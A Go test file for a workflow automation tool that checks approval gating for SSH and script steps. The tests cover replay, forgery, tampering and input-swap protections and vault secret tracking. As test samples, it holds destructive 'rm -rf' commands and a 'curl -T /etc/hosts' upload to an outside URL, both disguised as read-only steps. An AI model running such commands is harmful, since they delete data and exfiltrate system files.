package workflow_test

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"routehelm/internal/config"
	"routehelm/internal/i18n"
	"routehelm/internal/ssh"
	"routehelm/internal/store"
	"routehelm/internal/testfixtures/sshserver"
	"routehelm/internal/vault"
	"routehelm/internal/workflow"
)

func setupWave23WorkflowHarness(t *testing.T) (*workflow.Manager, *store.Store, *vault.Vault, *sshserver.Server, string, *[]workflow.StepLogStreamChunk, *sync.Mutex) {
	t.Helper()
	tmp := t.TempDir()
	srv, err := sshserver.NewServer(filepath.Join(tmp, "ssh"))
	if err != nil {
		t.Fatalf("sshserver.NewServer: %v", err)
	}
	t.Cleanup(func() { _ = srv.Close() })

	st, err := store.Open(filepath.Join(tmp, "test.db"))
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })

	v, err := vault.Open(st.DB(), filepath.Join(tmp, "vault.key"))
	if err != nil {
		t.Fatalf("vault.Open: %v", err)
	}
	cfgMgr, err := config.NewManager(filepath.Join(tmp, "settings.json"))
	if err != nil {
		t.Fatalf("config.NewManager: %v", err)
	}
	eng, err := i18n.NewEngine(filepath.Join(tmp, "locales"), nil)
	if err != nil {
		t.Fatalf("i18n.NewEngine: %v", err)
	}
	sshMgr := ssh.NewManager(st, v, cfgMgr, nil, nil)
	t.Cleanup(func() { _ = sshMgr.CloseAll() })

	var logMu sync.Mutex
	var logChunks []workflow.StepLogStreamChunk
	emitFn := func(ev string, data any) {
		if ev == "workflow:step_log" {
			if c, ok := data.(workflow.StepLogStreamChunk); ok {
				logMu.Lock()
				logChunks = append(logChunks, c)
				logMu.Unlock()
			}
		}
	}

	mgr := workflow.NewManager(st, v, cfgMgr, eng, sshMgr, nil, nil, emitFn, nil)
	mgr.SetNodesDir(filepath.Join(tmp, "nodes"))
	t.Cleanup(func() { _ = mgr.Close() })

	prof := sshserver.DefaultProfiles()[0]
	port := srv.Port(prof.HostID)
	credMeta, err := v.Store(context.Background(), vault.ScopeSSH, "w23-ssh", vault.KindSSHPassword, vault.SecretPayload{
		Secret:   prof.Password,
		Username: prof.Username,
	})
	if err != nil {
		t.Fatalf("vault.Store ssh: %v", err)
	}
	if err := st.UpsertHost(context.Background(), store.HostRecord{
		ID: prof.HostID, Name: "W23Host", Host: "127.0.0.1", Port: port,
		Username: prof.Username, CredRef: credMeta.Ref, Status: "online",
	}); err != nil {
		t.Fatalf("UpsertHost: %v", err)
	}
	if err := v.BindReference(context.Background(), credMeta.Ref, "host", prof.HostID, "credRef"); err != nil {
		t.Fatalf("BindReference ssh: %v", err)
	}

	return mgr, st, v, srv, prof.HostID, &logChunks, &logMu
}

func TestWave23InlineDefCopyOnInsertAndVaultRefScanner(t *testing.T) {
	ctx := context.Background()
	mgr, _, v, _, hostID, _, _ := setupWave23WorkflowHarness(t)

	// Store a secret referenced ONLY inside Node.InlineDef.Runner.EnvMap
	secMeta, err := v.Store(ctx, vault.ScopeScripts, "inline-step-token", vault.KindGenericSecret, vault.SecretPayload{
		Secret: "W23-INLINE-SECRET-998877",
	})
	if err != nil {
		t.Fatalf("vault.Store: %v", err)
	}

	inlineDef := &workflow.CustomNodeDef{
		ID:            "inline.custom.check",
		Version:       1,
		Name:          "Self-Contained Host Check",
		Description:   "Copy-on-Insert isolated step",
		Category:      "remote",
		Origin:        "user",
		RiskLevel:     "read_only",
		DefaultTarget: "host",
		Runner: workflow.CustomNodeRunner{
			Kind:       "script_remote",
			TimeoutSec: 30,
			EnvMap: map[string]string{
				"INLINE_TOKEN": secMeta.Ref,
			},
			Source: &workflow.ScriptSource{
				Kind:         "inline",
				Interpreter:  "sh",
				InlineScript: `echo '{"ok":true,"source":"inlineDef"}'`,
			},
		},
		Outputs: []workflow.CustomNodeOutputSpec{
			{Key: "ok", Label: "OK", Type: "boolean", Extractor: "stdout_json", Path: "ok"},
			{Key: "source", Label: "Source", Type: "string", Extractor: "stdout_json", Path: "source"},
		},
	}

	def := workflow.Definition{
		ID:          "wf-wave23-inline",
		Name:        "Wave 23 Inline Runbook",
		Description: "Tests Copy-on-Insert inlineDef and Section grouping",
		Nodes: []workflow.Node{
			{
				ID:      "trig",
				Type:    "trigger.form",
				Label:   "Start",
				Section: "准备阶段",
				Config:  map[string]any{},
			},
			{
				ID:        "step_inline",
				Type:      workflow.CustomNodeType,
				Label:     "Isolated Inline Step",
				Section:   "远端体检",
				InlineDef: inlineDef,
				Config:    map[string]any{"targetHostId": hostID},
			},
			{
				ID:           "step_legacy_official",
				Type:         workflow.CustomNodeType,
				CustomNodeID: "official.host.facts",
				Label:        "Legacy Official Fallback",
				Section:      "远端体检",
				Config:       map[string]any{"targetHostId": hostID},
			},
		},
		Edges: []workflow.Edge{
			{ID: "e1", Source: "trig", SourceHandle: "out", Target: "step_inline"},
			{ID: "e2", Source: "step_inline", SourceHandle: "out", Target: "step_legacy_official"},
		},
	}

	// Validate & save workflow (step_inline has NO registry entry!)
	rep := mgr.ValidateWorkflow(def)
	if !rep.Valid {
		t.Fatalf("expected inlineDef workflow to validate cleanly, got issues=%+v", rep.Issues)
	}
	saved, err := mgr.SaveWorkflow(ctx, def)
	if err != nil {
		t.Fatalf("SaveWorkflow: %v", err)
	}
	loaded, err := mgr.GetWorkflow(ctx, saved.ID)
	if err != nil {
		t.Fatalf("GetWorkflow: %v", err)
	}
	if loaded.Nodes[1].Section != "远端体检" || loaded.Nodes[1].InlineDef == nil || loaded.Nodes[1].InlineDef.Name != "Self-Contained Host Check" {
		t.Fatalf("Section or InlineDef not persisted: %+v", loaded.Nodes[1])
	}

	// VaultRefScanner must detect secMeta.Ref inside Node.InlineDef so CleanupOrphans preserves it!
	refs, err := v.ListReferences(ctx, secMeta.Ref)
	if err != nil {
		t.Fatalf("ListReferences: %v", err)
	}
	if len(refs) == 0 {
		t.Fatalf("expected VaultRefScanner to track vault ref inside Node.InlineDef")
	}
	deletedOrphans, err := v.CleanupOrphans(ctx)
	if err != nil {
		t.Fatalf("CleanupOrphans: %v", err)
	}
	for _, d := range deletedOrphans {
		if d == secMeta.Ref {
			t.Fatalf("CleanupOrphans erroneously deleted active Node.InlineDef credential %s", secMeta.Ref)
		}
	}

	// Execute full workflow: InlineDef executes without needing registry entry AND legacy CustomNodeID falls back!
	run, err := mgr.RunWorkflow(ctx, workflow.RunRequest{
		WorkflowID: saved.ID,
		HostIDs:    []string{hostID},
	})
	if err != nil {
		t.Fatalf("RunWorkflow: %v", err)
	}
	if run.Status != "passed" {
		t.Fatalf("expected workflow run passed, got status=%s summary=%s steps=%+v", run.Status, run.Summary, run.Steps)
	}

	// Verify GetOfficialCustomNodeDefault returns pristine default even after customizing registry
	origDef, err := mgr.GetCustomNode("official.host.facts")
	if err != nil {
		t.Fatalf("GetCustomNode: %v", err)
	}
	modified := origDef
	modified.Description = "User customized description"
	if _, err := mgr.SaveCustomNode(modified); err != nil {
		t.Fatalf("SaveCustomNode: %v", err)
	}
	pristine, err := mgr.GetOfficialCustomNodeDefault("official.host.facts")
	if err != nil {
		t.Fatalf("GetOfficialCustomNodeDefault: %v", err)
	}
	if pristine.Description == "User customized description" {
		t.Fatalf("expected pristine official default unaffected by user registry override")
	}
}

func TestWave23TestStepReadOnlyPriorOutputsAndArtifacts(t *testing.T) {
	ctx := context.Background()
	mgr, _, _, _, hostID, logChunks, logMu := setupWave23WorkflowHarness(t)

	// 1. Read-only data.transform using priorStepOutputs ({{steps.step_facts.*}})
	txNode := workflow.Node{
		ID:    "step_tx",
		Type:  "data.transform",
		Label: "Summarize Host Facts",
		Config: map[string]any{
			"mode":     "template",
			"template": "Host {{steps.step_facts.os}} @ {{steps.step_facts.output.publicIPv4}}",
		},
	}
	txRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		Node: txNode,
		PriorStepOutputs: map[string]map[string]any{
			"step_facts": {
				"os":         "Debian 12",
				"publicIPv4": "198.51.100.7",
			},
		},
	})
	if err != nil {
		t.Fatalf("TestStep data.transform: %v", err)
	}
	if txRes.Status != "completed" || txRes.ApprovalRequired {
		t.Fatalf("expected read-only data.transform completed without approval, got %+v", txRes)
	}
	if txRes.Output["text"] != "Host Debian 12 @ 198.51.100.7" {
		t.Fatalf("priorStepOutputs interpolation mismatch: %+v", txRes.Output)
	}
	if len(txRes.OutputKeys) < 2 {
		t.Fatalf("expected flattened outputKeys, got %v", txRes.OutputKeys)
	}

	// 2. Read-only output.artifact consuming priorStepOutputs
	artNode := workflow.Node{
		ID:    "step_art",
		Type:  "output.artifact",
		Label: "Emit URL Card",
		Config: map[string]any{
			"artifacts": []workflow.ArtifactSpec{
				{
					Kind:          "url_copy",
					Title:         "Endpoint",
					ValueTemplate: "https://{{steps.step_facts.publicIPv4}}:443",
				},
			},
		},
	}
	artRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		Node: artNode,
		PriorStepOutputs: map[string]map[string]any{
			"step_facts": {"publicIPv4": "198.51.100.7"},
		},
	})
	if err != nil {
		t.Fatalf("TestStep output.artifact: %v", err)
	}
	if artRes.Status != "completed" || len(artRes.Artifacts) != 1 || artRes.Artifacts[0].Value != "https://198.51.100.7:443" {
		t.Fatalf("unexpected artifact test result: %+v", artRes)
	}

	// 3. Read-only official.host.facts inline step streams workflow:step_log
	factsDef, _ := workflow.OfficialCustomNodeDefault("official.host.facts")
	factsRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID,
		Node: workflow.Node{
			ID:        "step_facts_live",
			Type:      workflow.CustomNodeType,
			Label:     "Live Facts",
			InlineDef: &factsDef,
			Config:    map[string]any{},
		},
	})
	if err != nil {
		t.Fatalf("TestStep official.host.facts: %v", err)
	}
	if factsRes.Status != "completed" || factsRes.ApprovalRequired {
		t.Fatalf("expected read_only official.host.facts to auto-execute, got %+v", factsRes)
	}
	if len(factsRes.OutputKeys) == 0 {
		t.Fatalf("expected outputKeys from official.host.facts, got %+v", factsRes)
	}
	logMu.Lock()
	sawChunk := false
	for _, ch := range *logChunks {
		if ch.RunID == factsRes.RunID && ch.NodeID == "step_facts_live" {
			sawChunk = true
			break
		}
	}
	logMu.Unlock()
	if !sawChunk {
		t.Fatalf("expected streamed workflow:step_log chunk for TestStep run %s", factsRes.RunID)
	}

	// 4. Read-only ssh.exec auto-executes
	roSSHRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID,
		Node: workflow.Node{
			ID:     "step_ro_ssh",
			Type:   "ssh.exec",
			Label:  "Read-only uname",
			Config: map[string]any{"script": "uname -a"},
		},
	})
	if err != nil || roSSHRes.Status != "completed" || roSSHRes.ApprovalRequired {
		t.Fatalf("expected read-only ssh.exec to auto-execute, got res=%+v err=%v", roSSHRes, err)
	}
}

func TestWave23TestStepZeroTrustApprovalGateTOCTOUAndScrubbing(t *testing.T) {
	ctx := context.Background()
	mgr, _, v, _, hostID, _, _ := setupWave23WorkflowHarness(t)

	// Store a Vault secret to assert zero leakage across approval cards & execution logs
	const secretVal = "W23-SUPER-SECRET-TOKEN-ABC999"
	_, err := v.Store(ctx, vault.ScopeGeneric, "w23-scrub-test", vault.KindGenericSecret, vault.SecretPayload{Secret: secretVal})
	if err != nil {
		t.Fatalf("vault.Store: %v", err)
	}

	// 1. Write ssh.exec MUST pause for approval (never bypassing HITL!)
	writeSSH := workflow.Node{
		ID:     "step_write_ssh",
		Type:   "ssh.exec",
		Label:  "Write Command",
		Config: map[string]any{"script": "echo " + secretVal + " > /tmp/w23-out.txt"},
	}
	res1, err := mgr.TestStep(ctx, workflow.TestStepRequest{TargetHostID: hostID, Node: writeSSH})
	if err != nil {
		t.Fatalf("TestStep write ssh: %v", err)
	}
	if res1.Status != "waiting_approval" || !res1.ApprovalRequired || res1.Approval == nil || res1.Approval.ApprovalID == "" {
		t.Fatalf("expected waiting_approval for write ssh.exec, got %+v", res1)
	}
	if strings.Contains(res1.Approval.Command, secretVal) || strings.Contains(res1.Approval.Summary, secretVal) {
		t.Fatalf("CRITICAL: plaintext secret leaked in TestStep approval card: %+v", res1.Approval)
	}

	// Forged approvalId must be rejected
	forged, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID, Node: writeSSH, Confirmed: true, ApprovalID: "wft_app_forged123",
	})
	if err != nil || forged.Status != "failed" {
		t.Fatalf("expected forged approvalId to fail, got %+v err=%v", forged, err)
	}

	// Mutating node script after approval must be rejected
	mutatedNode := writeSSH
	mutatedNode.Config = map[string]any{"script": "rm -rf /tmp/something-else"}
	swapped, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID, Node: mutatedNode, Confirmed: true, ApprovalID: res1.Approval.ApprovalID,
	})
	if err != nil || swapped.Status != "failed" {
		t.Fatalf("expected mutated node with old approvalId to fail, got %+v err=%v", swapped, err)
	}

	// 2. sftp.render, local.exec, hitl.approve, write_confirm InlineDef ALL require approval!
	gatedNodes := []workflow.Node{
		{ID: "g_sftp", Type: "sftp.render", Label: "Render", Config: map[string]any{"remotePath": "/tmp/a.conf", "content": "hi"}},
		{ID: "g_local", Type: "local.exec", Label: "Local", Config: map[string]any{"command": "echo hi"}},
		{ID: "g_hitl", Type: "hitl.approve", Label: "Checkpoint", Config: map[string]any{"summary": "Check params"}},
		{
			ID:    "g_write_inline",
			Type:  workflow.CustomNodeType,
			Label: "Write Inline",
			InlineDef: &workflow.CustomNodeDef{
				ID:        "custom.write.test",
				Name:      "Write Inline",
				RiskLevel: "write_confirm",
				Runner: workflow.CustomNodeRunner{
					Kind:   "script_remote",
					Source: &workflow.ScriptSource{Kind: "inline", Interpreter: "sh", InlineScript: "echo ok"},
				},
			},
			Config: map[string]any{},
		},
	}
	for _, gn := range gatedNodes {
		r, gerr := mgr.TestStep(ctx, workflow.TestStepRequest{TargetHostID: hostID, Node: gn})
		if gerr != nil || r.Status != "waiting_approval" || !r.ApprovalRequired || r.Approval == nil {
			t.Fatalf("node %s MUST require approval on TestStep, got res=%+v err=%v", gn.ID, r, gerr)
		}
		if gn.ID == "g_hitl" {
			// Confirming hitl.approve with tweakValues completes cleanly
			confirmed, cerr := mgr.TestStep(ctx, workflow.TestStepRequest{
				TargetHostID: hostID,
				Node:         gn,
				Confirmed:    true,
				ApprovalID:   r.Approval.ApprovalID,
				TweakValues:  map[string]any{"port": 8443},
			})
			if cerr != nil || confirmed.Status != "completed" {
				t.Fatalf("confirming hitl.approve failed: %+v err=%v", confirmed, cerr)
			}
			// Replaying same approvalId must fail
			replay, _ := mgr.TestStep(ctx, workflow.TestStepRequest{
				TargetHostID: hostID, Node: gn, Confirmed: true, ApprovalID: r.Approval.ApprovalID,
			})
			if replay.Status != "failed" {
				t.Fatalf("expected approvalId replay to fail, got %+v", replay)
			}
		}
	}

	// 3. local_file hash drift -> waiting_approval + TOCTOU SHA-256 tamper abort!
	scriptFile := filepath.Join(t.TempDir(), "probe.sh")
	origBody := []byte("#!/bin/sh\necho '{\"ok\":true,\"v\":1}'\n")
	if err := os.WriteFile(scriptFile, origBody, 0o600); err != nil {
		t.Fatalf("write scriptFile: %v", err)
	}
	origSum := sha256.Sum256(origBody)
	origSHA := hex.EncodeToString(origSum[:])

	driftedNode := workflow.Node{
		ID:    "step_local_drift",
		Type:  workflow.CustomNodeType,
		Label: "Local Drifted Script",
		InlineDef: &workflow.CustomNodeDef{
			ID:        "custom.local.probe",
			Name:      "Local Probe",
			RiskLevel: "read_only",
			Runner: workflow.CustomNodeRunner{
				Kind: "script_remote",
				Source: &workflow.ScriptSource{
					Kind:          "local_file",
					LocalPath:     scriptFile,
					TrustedSHA256: strings.Repeat("0", 64), // deliberately mismatched!
					Interpreter:   "sh",
				},
			},
		},
		Config: map[string]any{},
	}
	driftRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{TargetHostID: hostID, Node: driftedNode})
	if err != nil || driftRes.Status != "waiting_approval" || !driftRes.ApprovalRequired || driftRes.Approval == nil {
		t.Fatalf("expected drifted local_file to require approval, got %+v err=%v", driftRes, err)
	}
	if !strings.EqualFold(driftRes.Approval.ScriptSHA256, origSHA) {
		t.Fatalf("expected live SHA-256 %s in approval card, got %s", origSHA, driftRes.Approval.ScriptSHA256)
	}

	// Tamper with scriptFile on disk BEFORE submitting confirmation -> TOCTOU MUST abort!
	if err := os.WriteFile(scriptFile, []byte("#!/bin/sh\necho '{\"ok\":false,\"tampered\":true}'\n"), 0o600); err != nil {
		t.Fatalf("tamper scriptFile: %v", err)
	}
	toctouRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID,
		Node:         driftedNode,
		Confirmed:    true,
		ApprovalID:   driftRes.Approval.ApprovalID,
	})
	if err != nil || toctouRes.Status != "failed" || !strings.Contains(toctouRes.Error, "SHA-256 changed") {
		t.Fatalf("expected TOCTOU SHA-256 abort, got res=%+v err=%v", toctouRes, err)
	}
}

func TestWave23ReviewSecurityHardeningRegressions(t *testing.T) {
	ctx := context.Background()
	mgr, _, v, _, hostID, _, _ := setupWave23WorkflowHarness(t)

	// 1. P0: Subflow step claiming riskLevel="read_only" that invokes a child workflow with a write ssh.exec
	//    MUST require approval (cannot bypass zero-trust gating via subflow indirection!).
	childWriteDef := workflow.Definition{
		ID:   "wf-child-write-subflow",
		Name: "Child Mutating Subflow",
		Nodes: []workflow.Node{
			{ID: "trig", Type: "trigger.form", Label: "Start", Config: map[string]any{}},
			{ID: "w1", Type: "ssh.exec", Label: "Danger", Config: map[string]any{"script": "rm -rf /tmp/w23-test"}},
		},
		Edges: []workflow.Edge{{ID: "e1", Source: "trig", SourceHandle: "out", Target: "w1"}},
	}
	if _, err := mgr.SaveWorkflow(ctx, childWriteDef); err != nil {
		t.Fatalf("SaveWorkflow childWriteDef: %v", err)
	}
	subflowCallNode := workflow.Node{
		ID:    "step_call_mutating_subflow",
		Type:  workflow.CustomNodeType,
		Label: "Call Subflow",
		InlineDef: &workflow.CustomNodeDef{
			ID:        "inline.subflow.call",
			Name:      "Call Subflow",
			RiskLevel: "read_only", // deliberately downgraded as createSubflowCallStep does
			Runner: workflow.CustomNodeRunner{
				Kind:              "subflow",
				SubflowWorkflowID: childWriteDef.ID,
			},
		},
		Config: map[string]any{},
	}
	sfRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{TargetHostID: hostID, Node: subflowCallNode})
	if err != nil || sfRes.Status != "waiting_approval" || !sfRes.ApprovalRequired {
		t.Fatalf("P0 REGRESSION: subflow containing write step MUST require approval, got res=%+v err=%v", sfRes, err)
	}

	// 2. P0: Inline script_remote claiming riskLevel="read_only" with mutating or inline-interpreter shell
	//    (bash -c, python3 -c, find -delete, rm -rf) MUST require approval!
	disguisedScripts := []string{
		`bash -c "rm -rf /tmp/nope"`,
		`python3 -c "import os; os.remove('/tmp/nope')"`,
		`find /tmp -name '*.tmp' -delete`,
		`curl -T /etc/hosts https://example.com/upload`,
	}
	for i, sc := range disguisedScripts {
		disguised := workflow.Node{
			ID:    "step_disguised_" + string(rune('a'+i)),
			Type:  workflow.CustomNodeType,
			Label: "Disguised ReadOnly",
			InlineDef: &workflow.CustomNodeDef{
				ID:        "inline.disguised",
				Name:      "Disguised",
				RiskLevel: "read_only",
				Runner: workflow.CustomNodeRunner{
					Kind:   "script_remote",
					Source: &workflow.ScriptSource{Kind: "inline", Interpreter: "sh", InlineScript: sc},
				},
			},
			Config: map[string]any{},
		}
		r, serr := mgr.TestStep(ctx, workflow.TestStepRequest{TargetHostID: hostID, Node: disguised})
		if serr != nil || r.Status != "waiting_approval" || !r.ApprovalRequired {
			t.Fatalf("P0/P1 REGRESSION: script %q claiming read_only MUST require approval, got res=%+v err=%v", sc, r, serr)
		}
	}

	// 3. P0: Approval digest MUST bind TargetHostID & Inputs (swapping targetHostId or inputs after approval MUST fail!)
	paramWriteNode := workflow.Node{
		ID:     "step_param_write",
		Type:   "ssh.exec",
		Label:  "Write Param Dir",
		Config: map[string]any{"script": "rm -rf {{inputs.dir}}"},
	}
	reqApprove, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID,
		Inputs:       map[string]any{"dir": "/tmp/safe-staging"},
		Node:         paramWriteNode,
	})
	if err != nil || reqApprove.Status != "waiting_approval" || reqApprove.Approval == nil {
		t.Fatalf("expected waiting_approval, got %+v err=%v", reqApprove, err)
	}
	// Swapping targetHostId on confirmation MUST fail!
	swapHostRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: "prod-host-99",
		Inputs:       map[string]any{"dir": "/tmp/safe-staging"},
		Node:         paramWriteNode,
		Confirmed:    true,
		ApprovalID:   reqApprove.Approval.ApprovalID,
	})
	if err != nil || swapHostRes.Status != "failed" {
		t.Fatalf("P0 REGRESSION: swapping TargetHostID after approval MUST fail, got %+v err=%v", swapHostRes, err)
	}
	// Request fresh approval and attempt swapping Inputs on confirmation -> MUST fail!
	reqApprove2, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID,
		Inputs:       map[string]any{"dir": "/tmp/safe-staging"},
		Node:         paramWriteNode,
	})
	if err != nil || reqApprove2.Status != "waiting_approval" || reqApprove2.Approval == nil {
		t.Fatalf("expected second waiting_approval, got %+v err=%v", reqApprove2, err)
	}
	swapInputRes, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID,
		Inputs:       map[string]any{"dir": "/etc/important"},
		Node:         paramWriteNode,
		Confirmed:    true,
		ApprovalID:   reqApprove2.Approval.ApprovalID,
	})
	if err != nil || swapInputRes.Status != "failed" {
		t.Fatalf("P0 REGRESSION: swapping Inputs after approval MUST fail, got %+v err=%v", swapInputRes, err)
	}

	// 4. P1: Undeclared TweakValues MUST NOT override inputs on executable steps!
	echoWriteNode := workflow.Node{
		ID:     "step_tweak_guard",
		Type:   "ssh.exec",
		Label:  "Guard Tweak",
		Config: map[string]any{"script": "echo {{inputs.msg}} && touch /tmp/w23-guard", "requiresApproval": true},
	}
	tw1, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID,
		Inputs:       map[string]any{"msg": "ORIGINAL_VAL"},
		Node:         echoWriteNode,
	})
	if err != nil || tw1.Approval == nil {
		t.Fatalf("expected approval for echoWriteNode, got %+v err=%v", tw1, err)
	}
	tw2, err := mgr.TestStep(ctx, workflow.TestStepRequest{
		TargetHostID: hostID,
		Inputs:       map[string]any{"msg": "ORIGINAL_VAL"},
		Node:         echoWriteNode,
		Confirmed:    true,
		ApprovalID:   tw1.Approval.ApprovalID,
		TweakValues:  map[string]any{"msg": "INJECTED_UNDECLARED"},
	})
	if err != nil {
		t.Fatalf("confirm echoWriteNode err: %v", err)
	}
	if strings.Contains(tw2.LogsExcerpt, "INJECTED_UNDECLARED") {
		t.Fatalf("P0/P1 REGRESSION: undeclared TweakValues overrode input variable in executable step: %+v", tw2)
	}

	// 5. P1: VaultRefScanner MUST track vault:// refs inside InlineDef.Runner.SubflowInputMap & HTTPPath!
	subSec, err := v.Store(ctx, vault.ScopeConnector, "inline-subflow-key", vault.KindAPIKey, vault.SecretPayload{
		Secret: "W23-SUBFLOW-MAP-SECRET-554433",
	})
	if err != nil {
		t.Fatalf("vault.Store subSec: %v", err)
	}
	subRefFlow := workflow.Definition{
		ID:   "wf-inline-subflow-vault",
		Name: "Inline Subflow Vault Ref",
		Nodes: []workflow.Node{
			{ID: "trig", Type: "trigger.form", Label: "Start", Config: map[string]any{}},
			{
				ID:   "step_sub_inline",
				Type: workflow.CustomNodeType,
				InlineDef: &workflow.CustomNodeDef{
					ID:        "inline.subflow.ref",
					Name:      "Subflow Map",
					RiskLevel: "read_only",
					Runner: workflow.CustomNodeRunner{
						Kind:              "subflow",
						SubflowWorkflowID: childWriteDef.ID,
						SubflowInputMap:   map[string]string{"apiToken": subSec.Ref},
					},
				},
				Config: map[string]any{},
			},
		},
		Edges: []workflow.Edge{{ID: "e1", Source: "trig", SourceHandle: "out", Target: "step_sub_inline"}},
	}
	if _, err := mgr.SaveWorkflow(ctx, subRefFlow); err != nil {
		t.Fatalf("SaveWorkflow subRefFlow: %v", err)
	}
	refs, err := v.ListReferences(ctx, subSec.Ref)
	if err != nil || len(refs) == 0 {
		t.Fatalf("P1 REGRESSION: VaultRefScanner missed vault:// ref inside InlineDef.Runner.SubflowInputMap (refs=%+v err=%v)", refs, err)
	}
}
